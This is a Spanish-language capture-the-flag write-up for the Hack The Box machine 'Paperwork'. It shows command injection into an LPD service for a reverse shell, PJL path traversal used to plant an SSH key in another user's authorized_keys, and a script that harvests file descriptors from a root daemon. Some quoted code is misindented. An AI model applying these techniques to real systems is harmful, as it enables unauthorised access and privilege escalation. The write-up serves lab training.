# Writeup: Paperwork (Hack The Box)
Guía de resolución de la máquina "Paperwork" de Hack The Box.

* **Sistema Operativo:** Linux
* **IP Objetivo:** `10.129.248.117`
* **Dominio:** `paperwork.htb`
* **Recursos:** [exploit.py](./Recursos/exploit.py) | [privesc_fd.py](./Recursos/privesc_fd.py)

---

## 1. Reconocimiento y Enumeración

Comprobamos conectividad con la máquina objetivo:

```bash
ping -c 4 10.129.248.117
```

Al intentar acceder a la web por IP `[http://10.129.248.117]`, redirige al dominio `[http://paperwork.htb]`. Lo añadimos a `/etc/hosts` para resolverlo localmente:

```bash
nano /etc/hosts
# Agregar: 10.129.248.117 paperwork.htb
cat /etc/hosts
```

Realizamos un escaneo inicial con Nmap:

```bash
sudo nmap -Pn -sS -sV -O -A -T4 -p 1-1000 -oA Paperwork 10.129.248.117
```

Puertos encontrados en el escaneo inicial:

* `22/tcp`: SSH
* `80/tcp`: HTTP

### Análisis Web

En la web encontramos un enlace para descargar el archivo comprimido de `paperwork-archive-v1.02`:

```bash
curl -s http://paperwork.htb/ | grep -A2 -B2 "archive-v1"
```

Al extraer el `.zip` revisamos `server.py`. El servicio escucha en el puerto `1515` y pasa `job_name` directamente a `subprocess.Popen(..., shell=True)`, lo que permite Command Injection:

```python
print(f"{self.id} Executing archive for: {job_name}")
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)

self.sock.send(b'\x00')
self.sock.send(b'\x00')
while self.sock.recv(4096):
    pass
    break
    
    class LpdServer:
    
    def __init__(self, ip='0.0.0.0', port=1515):
    self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    self.server.bind((ip, port))
    self.server.listen(100)
    print(f"[*] LPD Server listening on {port}")
    
    def run(self):
    while True:
        sock, addr = self.server.accept()
        LpdHandler(sock, addr).start()
        
        if __name__ == "__main__":
            LpdServer(port=1515).run()
```

Verificamos con Nmap que el puerto `1515` esté abierto:

```bash
sudo nmap -Pn -sV -p 1515 10.129.248.117
PORT     STATE SERVICE        VERSION
1515/tcp open  ifor-protocol?
```

---

## 2. Explotación

Abrimos un listener en nuestra máquina:

```bash
nc -lvnp 4444
```

Modificamos nuestro archivo con nuestra IP (guardado en `./Recursos/exploit.py`) y ejecutamos nuestro exploit  para enviar el payload al puerto `1515`:

```bash
python3 ./Recursos/exploit.py
```

Regresamos a la consola donde demajos el escucha en el puerto 4444;

```bash
nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.129.248.117 44600
bash: cannot set terminal process group (993): Inappropriate ioctl for device
bash: no job control in this shell
lp@paperwork:/opt/LPDServer$
```

Al recibir la shell como `lp` en `/opt/LPDServer`, mejoramos la terminal, con los siguientes comandos:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Presionar Ctrl + Z para salir
stty raw -echo; fg
# Presionar Enter
export TERM=xterm
```

---

## 3. Movimiento Lateral (lp -> archivist)

Una vez obtenida la shell como `lp`, enumeramos el sistema para identificar otros usuarios, servicios internos y posibles vías de movimiento lateral.

### Enumeración inicial

Primero revisamos `/home`. Encontramos el directorio de `archivist`, pero nuestro usuario no tiene permisos para acceder a su contenido:

```bash
lp@paperwork:/$ ls /home/
archivist

lp@paperwork:/$ cd /home/archivist/
bash: cd: archivist/: Permission denied

lp@paperwork:/home$ ls archivist/
ls: cannot open directory 'archivist/': Permission denied
```

Como no podemos acceder directamente al directorio, revisamos los servicios que están escuchando en la máquina:

```bash
netstat -tuln
```

Entre los resultados destacan dos puertos ligados únicamente a `localhost`:

```text
tcp  0  0 127.0.0.1:9100  0.0.0.0:*  LISTEN
tcp  0  0 127.0.0.1:1337  0.0.0.0:*  LISTEN
```

El puerto `9100` suele estar asociado a servicios de impresión JetDirect/PJL. Aunque también aparece el puerto `1337`, en esta fase nos centramos en el servicio del puerto `9100`.

### Identificación y enumeración del servicio PJL

Podemos consultar el servicio localmente utilizando Python y sockets. Primero solicitamos su identificación:

```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100),3); s.settimeout(3); s.sendall(b"@PJL INFO ID\r\n"); print(s.recv(4096)); s.close()'
```

La respuesta identifica el dispositivo como:

```text
HP LASERJET 4ML
```

Después solicitamos el listado del directorio raíz del sistema de archivos expuesto por PJL:

```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100),3); s.settimeout(3); s.sendall(b"@PJL FSDIRLIST NAME=\"0:\"\r\n"); print(s.recv(4096)); s.close()'
```

Obtenemos:

```text
. TYPE=DIR
.. TYPE=DIR
logs TYPE=DIR SIZE=4096
jetdirect.py TYPE=FILE SIZE=5119
```

Esto nos revela dos elementos: un directorio `logs` y el archivo `jetdirect.py`. El siguiente paso es descargar y revisar el código del servicio.

### Lectura del código `jetdirect.py`

Utilizamos el comando `@PJL FSUPLOAD` para leer el archivo:

```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100)); s.settimeout(3); s.sendall(b"@PJL FSUPLOAD NAME=\"0:jetdirect.py\"\r\n"); print(s.recv(10000).decode(errors="replace")); s.close()'
```

Al revisar el código encontramos la clase `Filesystem`, que se encarga de traducir las rutas solicitadas por PJL y realizar las operaciones sobre archivos.

La función `_translate()` es especialmente importante:

```python
def _translate(self, path):
clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
return os.path.normpath(os.path.join(self._root, clean))
```

El código elimina el prefijo `0:`, normaliza las barras y utiliza `os.path.normpath()` para normalizar la ruta. Sin embargo, no comprueba que la ruta resultante permanezca dentro del directorio raíz autorizado (`self._root`).

Por tanto, `os.path.normpath()` no bloquea el Path Traversal: únicamente resuelve componentes como `..`. Si una ruta contiene suficientes segmentos `../`, el resultado puede apuntar fuera del directorio raíz.

También encontramos las funciones que permiten leer y escribir archivos:

```python
def read(self, path):
target = self._translate(path)
if os.path.isfile(target):
    with open(target, "rb") as f:
    return f.read()
    return None
    ```
    
```python
    def write(self, path, data):
    target = self._translate(path)
    try:
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as f:
    f.write(data)
    return "OK"
    except:
    return "FILEERROR=1"
```
    
La función `read()` permite leer archivos y `write()` permite escribirlos. Esta segunda función es la parte crítica para el movimiento lateral: el servicio no solamente expone lectura, también permite crear directorios y escribir archivos utilizando los permisos del proceso que ejecuta el servidor.
    
El código conecta estas funciones con los comandos PJL:
    
- `@PJL FSUPLOAD`: llama a `handle_upload()`, que utiliza `fs.read(path)` para devolver el contenido de un archivo.
- `@PJL FSDOWNLOAD`: llama a `handle_download()`, recibe los datos enviados por el cliente y utiliza `fs.write(path, data)` para guardarlos.
    
La función encargada de procesar las escrituras es:
    
```python
    def handle_download(command, client):
    m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
    if not m:
        return "FILEERROR=1"
        
        path, size = m.group(1), int(m.group(2))
        data = b""
        
        while len(data) < size:
            chunk = client._client.recv(min(size - len(data), 4096))
            if not chunk:
                break
                data += chunk
                
                return fs.write(path, data)
```
                
En conjunto, estas funciones permiten controlar la ruta de destino mediante el parámetro `NAME` y escribir el contenido enviado mediante `FSDOWNLOAD`. Como no existe una validación que impida salir del directorio raíz, podemos aprovechar el Path Traversal para escribir en ubicaciones accesibles por el usuario que ejecuta el servicio.
                
### Exploración del directorio y los registros
                
Antes de realizar la escritura, comprobamos el contenido del directorio `logs`:
                
```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100)); s.sendall(b"@PJL FSDIRLIST NAME=\"0:logs\"\r\n"); print(s.recv(4096).decode()); s.close()'
```
                
La respuesta muestra el archivo `commands.log`:
                
```text
. TYPE=DIR
.. TYPE=DIR
commands.log TYPE=FILE SIZE=662
```
                
Podemos leerlo mediante `FSUPLOAD`:
                
```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100)); s.sendall(b"@PJL FSUPLOAD NAME=\"0:logs/commands.log\"\r\n"); print(s.recv(4096).decode(errors="replace")); s.close()'
```
                
El registro contiene información sobre las conexiones recibidas y los comandos PJL ejecutados. Esto nos permite observar las consultas que hemos realizado y confirmar cómo interactúa el servicio con el protocolo.
                
### Identificación del usuario que ejecuta JetDirect
                
Ahora necesitamos conocer con qué permisos se ejecuta el proceso. Para ello utilizamos:
                
```bash
ps aux | grep -i jetdirect
```
                
Encontramos el proceso:
                
```text
archivi+  992  0.0  0.4  28040 17712 ?  Ss  Dec12  0:00 /usr/bin/python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/
```
                
El proceso pertenece a `archivist` y utiliza como directorio raíz:

```text
/home/archivist/printer/
```
                
Esto es importante porque las operaciones de lectura y escritura del servicio se realizan con los permisos de `archivist`, no con los de `lp`.
                
Aunque no podemos acceder directamente a `/home/archivist`, el servicio PJL sí puede operar sobre archivos con los permisos de su proceso. Si conseguimos escribir en una ubicación de `archivist`, podremos aprovechar esos permisos para obtener acceso como ese usuario.
                
### Comprobación del directorio SSH
                
Generamos un par de claves SSH Ed25519 en `/tmp`:
                
```bash
ssh-keygen -t ed25519 -f /tmp/id_htb -N ""
```
                
Mostramos la clave pública para utilizarla posteriormente:
                
```bash
cat /tmp/id_htb.pub
```
                
Antes de escribirla, comprobamos si existe el directorio `.ssh` y si contiene `authorized_keys`:
                
```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100)); s.sendall(b"@PJL FSDIRLIST NAME=\"0:../.ssh\"\r\n"); print(s.recv(4096).decode()); s.close()'
```
                
La respuesta confirma que existe `authorized_keys` y que está vacío:
                
```text
. TYPE=DIR
.. TYPE=DIR
authorized_keys TYPE=FILE SIZE=0
```
                
La ruta `0:../.ssh` se interpreta respecto al directorio raíz del servicio (`/home/archivist/printer/`). Debido a la falta de validación de rutas, `../` permite acceder al directorio `/home/archivist/.ssh`.

### Escritura de la clave pública mediante FSDOWNLOAD

Utilizamos `@PJL FSDOWNLOAD` para escribir nuestra clave pública en el archivo `authorized_keys`.

El comando envía la ruta de destino, el tamaño del contenido y finalmente los datos de la clave que generamos antes:

```bash
python3 -c 'import socket; key=b"ssh-ed25519 [Tu llave aqui] lp@paperwork\n"; s=socket.create_connection(("127.0.0.1",9100)); s.sendall(b"@PJL FSDOWNLOAD NAME=\"0:../.ssh/authorized_keys\" SIZE="+str(len(key)).encode()+b"\r\n"+key); print(s.recv(4096).decode()); s.close()'
```

El servicio responde:

```text
OK
```

Para comprobar que la escritura se realizó correctamente, volvemos a leer el archivo:

```bash
python3 -c 'import socket; s=socket.create_connection(("127.0.0.1",9100)); s.sendall(b"@PJL FSUPLOAD NAME=\"0:../.ssh/authorized_keys\"\r\n"); print(s.recv(4096).decode(errors="replace")); s.close()'
```

La respuesta muestra la clave pública que acabamos de introducir. Con esto confirmamos que conseguimos escribir en `/home/archivist/.ssh/authorized_keys` utilizando el servicio JetDirect.

### Acceso SSH como archivist

Ahora que nuestra clave pública está autorizada, utilizamos la clave privada correspondiente para conectarnos como `archivist`:

```bash
ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -i /tmp/id_htb archivist@127.0.0.1
```

Una vez dentro, comprobamos el contenido del directorio personal:

```bash
archivist@paperwork:~$ ls
printer  user.txt
```

Finalmente, podemos leer la primera flag:

```bash
cat ~/user.txt
```

---

## 4. Escalada de Privilegios (archivist -> root)

Buscamos procesos relacionados con `paperwork` corriendo como `root`:

```bash
ps aux | grep paper
```

Encontramos `/usr/bin/paperwork-daemon` ejecutándose como `root`. Al conectarnos a su socket UNIX (`/run/paperwork/mgmt.sock`), el daemon responde con una alerta de seguridad y envía descriptores de archivo (File Descriptors) mediante `SCM_RIGHTS`.

Guardamos el script en `./Recursos/privesc_fd.py` (o lo creamos en `/tmp/root.py` en la víctima);

```python
import socket
import array
import os

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")

fds = array.array("i")
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_SPACE(2 * fds.itemsize))

for level, kind, data in ancdata:
    if level == socket.SOL_SOCKET and kind == socket.SCM_RIGHTS:
        usable = len(data) - (len(data) % fds.itemsize)
        fds.frombytes(data[:usable])
        
        
        for fd in fds:
            print(os.pread(fd, 4096, 0).decode(errors="replace"))
            
            s.close()
```
            
Lo ejecutamos en la máquina víctima:
            
```bash
python3 /tmp/root.py
```
            
En los descriptores recibidos obtenemos una contraseña:
            
### Acceso Root
            
Cambiamos a `root` con `su -` usando la contraseña obtenida y leemos la flag final:
            
```bash
su -
# Password:
ls -la /root
cat /root/root.txt
```
